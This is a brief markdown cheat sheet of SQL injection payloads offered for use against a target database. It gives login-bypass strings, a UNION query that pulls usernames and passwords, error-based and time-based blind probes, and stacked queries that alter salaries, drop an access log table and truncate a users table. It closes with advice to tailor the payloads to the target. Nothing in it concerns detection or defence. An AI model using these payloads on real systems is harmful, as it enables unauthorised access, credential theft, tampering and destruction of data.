# SQL Injection Payloads — Useful Reference

## Basic Authentication Bypass
- `' OR '1'='1' --`
- `admin' --`
- `' OR 'a'='a' --`

## UNION-based data exfiltration
- `'+UNION+SELECT+username,password+FROM+users--`
- Example:
```sql
' UNION SELECT username, password FROM users --
```

## Error-based payloads
- `' OR 1=CONVERT(int,(SELECT @@version))--`

## Time-based (blind) payloads (MySQL example)
- `' OR IF(SUBSTR((SELECT database()),1,1)='m',SLEEP(5),0)--`

## Stacked queries (if supported)
- `'; UPDATE Employees SET Salary = 900000 WHERE first_name = 'John' --`

## Other useful payloads
- `'; DROP TABLE access_log --`
- `'; TRUNCATE TABLE users --`

**Important:** Always tailor payloads to the target DB and escape characters appropriately.
